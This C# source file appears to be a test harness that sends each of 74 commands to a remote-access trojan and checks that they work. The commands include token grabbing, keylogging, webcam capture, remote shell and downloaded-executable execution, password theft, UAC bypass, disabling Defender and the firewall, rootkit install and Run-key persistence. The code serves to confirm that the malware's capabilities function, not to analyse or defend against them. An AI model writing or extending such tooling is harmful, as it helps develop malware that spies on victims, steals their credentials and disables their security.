using System;
using System.Collections.Generic;
using System.Linq;

namespace CommandVerifier
{
    internal enum ProofKind
    {
        /// <summary>Non-empty, non-stub text.</summary>
        Text,
        /// <summary>Text must contain <see cref="CommandSpec.ExpectContains"/>.</summary>
        Contains,
        /// <summary>At least one attachment, verified server-side by size only.</summary>
        Attachment,
        /// <summary>Attachment whose leading bytes are a PNG signature.</summary>
        PngAttachment,
        /// <summary>Attachment whose leading bytes are a JPEG signature.</summary>
        JpegAttachment,
        /// <summary>Attachment whose leading bytes are a RIFF/WAVE header.</summary>
        WavAttachment,
        /// <summary>Attachment must be a ZIP archive.</summary>
        ZipAttachment,
        /// <summary>!sysinfo fields are cross-checked against the local machine.</summary>
        SysInfo,
        /// <summary>!startup wrote the HKCU Run value.</summary>
        StartupRegistry,
        /// <summary>!volume scalar is read back locally and compared.</summary>
        VolumeScalar,
        /// <summary>!prockill reported no match.</summary>
        NoProcessKilled,
        /// <summary>Sent only for its side effect; the response text is not proof.</summary>
        SideEffectOnly
    }

    internal sealed class CommandSpec
    {
        public string Name;
        public string Payload;
        public int TimeoutMs = 60000;
        public bool AdminOnly;
        public bool Interactive;
        /// <summary>Local file posted with the command as files[0], for the upload-shaped handlers.</summary>
        public string AttachmentPath;
        public ProofKind Proof = ProofKind.Text;
        public string ExpectContains;


        public string Note;

        public string FirstWord
        {
            get
            {
                if (string.IsNullOrEmpty(Payload)) return string.Empty;
                int space = Payload.IndexOf(' ');
                return space < 0 ? Payload : Payload.Substring(0, space);
            }
        }
    }

    internal static class Commands
    {
        /// <summary>
        /// Commands that end the session or the process. Never run in the main pass: the
        /// verifier is talking to the same process the command kills. Each gets its own
        /// invocation via --only.
        /// </summary>
        public static readonly HashSet<string> Terminal = new HashSet<string>(StringComparer.OrdinalIgnoreCase)
        {
            "!kill", "!exit", "!shutdown", "!restart", "!logoff", "!bluescreen"
        };

        /// <summary>
        /// Commands that take over the input stack (lock the workstation, block the keyboard).
        /// These also run only via --only, because they would interrupt the operator or the pass.
        /// </summary>
        public static readonly HashSet<string> Interactive = new HashSet<string>(StringComparer.OrdinalIgnoreCase)
        {
            "!lock", "!block", "!unblock"
        };

        /// <summary>
        /// The 74 dispatch cases in Program.cs:1559-1901, in dispatch order. Payloads carry the
        /// arguments the handler needs; fixtures are created by Program before the pass.
        /// </summary>
        public static List<CommandSpec> All()
        {
            return new List<CommandSpec>
            {
                new CommandSpec { Name = "!grabtokens", Payload = "!grabtokens" },
                new CommandSpec { Name = "!getcams", Payload = "!getcams" },
                new CommandSpec { Name = "!selectcam", Payload = "!selectcam 0" },
                new CommandSpec { Name = "!webcampic", Payload = "!webcampic", Proof = ProofKind.JpegAttachment, TimeoutMs = 90000 },
                new CommandSpec { Name = "!message", Payload = "!message verify {runid}", Proof = ProofKind.Contains, ExpectContains = "verify {runid}" },
                new CommandSpec { Name = "!shell", Payload = "!shell whoami", Proof = ProofKind.Contains, TimeoutMs = 120000, ExpectContains = "{username}" },
                new CommandSpec { Name = "!exec", Payload = "!exec {exeurl}", Proof = ProofKind.Contains, TimeoutMs = 120000, ExpectContains = "Command executed!" },
                new CommandSpec { Name = "!ports", Payload = "!ports 127.0.0.1 445,80,443" },
                new CommandSpec { Name = "!ping", Payload = "!ping 127.0.0.1", Proof = ProofKind.Attachment, TimeoutMs = 60000 },
                new CommandSpec { Name = "!voice", Payload = "!voice verification tone" },
                new CommandSpec { Name = "!admincheck", Payload = "!admincheck", Proof = ProofKind.Contains, ExpectContains = "False" },
                new CommandSpec { Name = "!cd", Payload = "!cd {fixtures}", Proof = ProofKind.SideEffectOnly },
                new CommandSpec { Name = "!dir", Payload = "!dir", Proof = ProofKind.Contains, ExpectContains = "verify.txt" },
                new CommandSpec { Name = "!tail", Payload = "!tail {fixtures}\\verify.txt 5", Proof = ProofKind.Contains, ExpectContains = "{runid}" },
                new CommandSpec { Name = "!txtread", Payload = "!txtread {fixtures}\\verify.txt", Proof = ProofKind.Contains, ExpectContains = "{runid}" },
                new CommandSpec { Name = "!imgread", Payload = "!imgread {fixtures}\\verify.png", Proof = ProofKind.PngAttachment },
                new CommandSpec { Name = "!png", Payload = "!png", Proof = ProofKind.ZipAttachment, TimeoutMs = 120000 },
                new CommandSpec { Name = "!backup", Payload = "!backup {fixtures}", Proof = ProofKind.ZipAttachment, TimeoutMs = 120000 },
                new CommandSpec { Name = "!cleantemp", Payload = "!cleantemp", TimeoutMs = 90000 },
                new CommandSpec { Name = "!dbcheck", Payload = "!dbcheck {fixtures}\\verify.db" },
                new CommandSpec { Name = "!download", Payload = "!download {fixtures}\\verify.txt", Proof = ProofKind.Contains, ExpectContains = "{runid}" },
                new CommandSpec { Name = "!upload", Payload = "!upload {fixtures}\\uploaded.txt", AttachmentPath = "{fixtures}\\verify.png", Proof = ProofKind.SideEffectOnly },
                new CommandSpec { Name = "!uploadlink", Payload = "!uploadlink {fixtures}\\linked.txt {fileurl}", Proof = ProofKind.SideEffectOnly },
                new CommandSpec { Name = "!delete", Payload = "!delete {fixtures}\\todelete.txt", Proof = ProofKind.SideEffectOnly },
                new CommandSpec { Name = "!write", Payload = "!write verifier" },
                new CommandSpec { Name = "!wallpaper", Payload = "!wallpaper", AttachmentPath = "{fixtures}\\verify.png", Proof = ProofKind.SideEffectOnly },
                new CommandSpec { Name = "!clipboard", Payload = "!clipboard", Proof = ProofKind.Contains, ExpectContains = "{runid}" },
                new CommandSpec { Name = "!volume", Payload = "!volume 50", Proof = ProofKind.VolumeScalar },
                new CommandSpec { Name = "!activewin", Payload = "!activewin" },
                new CommandSpec { Name = "!idletime", Payload = "!idletime" },
                new CommandSpec { Name = "!currentdir", Payload = "!currentdir", Proof = ProofKind.Contains, ExpectContains = "{fixtures}" },
                new CommandSpec { Name = "!lock", Payload = "!lock", Interactive = true, Proof = ProofKind.SideEffectOnly, Note = "locks the console; own run" },
                new CommandSpec { Name = "!block", Payload = "!block", Interactive = true, AdminOnly = true },
                new CommandSpec { Name = "!unblock", Payload = "!unblock", Interactive = true, AdminOnly = true },
                new CommandSpec { Name = "!screenshot", Payload = "!screenshot", Proof = ProofKind.PngAttachment, TimeoutMs = 120000 },
                new CommandSpec { Name = "!ghost", Payload = "!ghost start", Proof = ProofKind.SideEffectOnly, TimeoutMs = 15000, Note = "followed by !ghost stop" },
                new CommandSpec { Name = "!frblo", Payload = "!frblo start", Proof = ProofKind.SideEffectOnly, TimeoutMs = 15000, Note = "followed by !frblo stop" },
                new CommandSpec { Name = "!keylog_start", Payload = "!keylog_start" },
                new CommandSpec { Name = "!keylog_dump", Payload = "!keylog_dump" },
                new CommandSpec { Name = "!keylog_stop", Payload = "!keylog_stop" },
                new CommandSpec { Name = "!exit", Payload = "!exit", TimeoutMs = 15000, Interactive = true, Proof = ProofKind.SideEffectOnly, Note = "terminal: own run" },
                new CommandSpec { Name = "!kill", Payload = "!kill {session}", TimeoutMs = 20000, Interactive = true, Proof = ProofKind.SideEffectOnly, Note = "terminal: own run" },
                new CommandSpec { Name = "!uacbypass", Payload = "!uacbypass", AdminOnly = true, Proof = ProofKind.SideEffectOnly },
                new CommandSpec { Name = "!shutdown", Payload = "!shutdown", TimeoutMs = 15000, Interactive = true, Proof = ProofKind.SideEffectOnly, Note = "terminal: own run" },
                new CommandSpec { Name = "!restart", Payload = "!restart", TimeoutMs = 15000, Interactive = true, Proof = ProofKind.SideEffectOnly, Note = "terminal: own run" },
                new CommandSpec { Name = "!logoff", Payload = "!logoff", TimeoutMs = 15000, Interactive = true, Proof = ProofKind.SideEffectOnly, Note = "terminal: own run" },
                new CommandSpec { Name = "!bluescreen", Payload = "!bluescreen", TimeoutMs = 15000, Interactive = true, Proof = ProofKind.SideEffectOnly, Note = "terminal: own run" },
                new CommandSpec { Name = "!datetime", Payload = "!datetime", Proof = ProofKind.Contains, ExpectContains = "{datemonth}" },
                new CommandSpec { Name = "!prockill", Payload = "!prockill notepad.exe", Proof = ProofKind.SideEffectOnly, Note = "verifier starts notepad first" },
                new CommandSpec { Name = "!disabledefender", Payload = "!disabledefender", AdminOnly = true, TimeoutMs = 120000 },
                new CommandSpec { Name = "!disablefirewall", Payload = "!disablefirewall", AdminOnly = true, TimeoutMs = 90000 },
                new CommandSpec { Name = "!audio", Payload = "!audio", AttachmentPath = "{fixtures}\\verify.wav", Proof = ProofKind.SideEffectOnly },
                new CommandSpec { Name = "!critproc", Payload = "!critproc" },
                new CommandSpec { Name = "!uncritproc", Payload = "!uncritproc" },
                new CommandSpec { Name = "!website", Payload = "!website https://example.com" },
                new CommandSpec { Name = "!disabletaskmgr", Payload = "!disabletaskmgr", AdminOnly = true },
                new CommandSpec { Name = "!enabletaskmgr", Payload = "!enabletaskmgr", AdminOnly = true },
                new CommandSpec { Name = "!startup", Payload = "!startup", Proof = ProofKind.StartupRegistry },
                new CommandSpec { Name = "!geolocate", Payload = "!geolocate" },
                new CommandSpec { Name = "!listprocess", Payload = "!listprocess" },
                new CommandSpec { Name = "!sysinfo", Payload = "!sysinfo", Proof = ProofKind.SysInfo },
                new CommandSpec { Name = "!services", Payload = "!services" },
                new CommandSpec { Name = "!disks", Payload = "!disks" },
                new CommandSpec { Name = "!netstat", Payload = "!netstat" },
                new CommandSpec { Name = "!env", Payload = "!env" },
                new CommandSpec { Name = "!wifi", Payload = "!wifi" },
                new CommandSpec { Name = "!battery", Payload = "!battery" },
                new CommandSpec { Name = "!ipconfig", Payload = "!ipconfig" },
                new CommandSpec { Name = "!uptime", Payload = "!uptime" },
                new CommandSpec { Name = "!docker", Payload = "!docker" },
                new CommandSpec { Name = "!password", Payload = "!password" },
                new CommandSpec { Name = "!rootkit", Payload = "!rootkit", AdminOnly = true, TimeoutMs = 90000 },
                new CommandSpec { Name = "!unrootkit", Payload = "!unrootkit", AdminOnly = true, TimeoutMs = 90000 },
                new CommandSpec { Name = "!help", Payload = "!help", Proof = ProofKind.Text }
            };
        }

        public static CommandSpec Find(string name)
        {
            return All().FirstOrDefault(c => string.Equals(c.Name, name, StringComparison.OrdinalIgnoreCase));
        }
    }
}
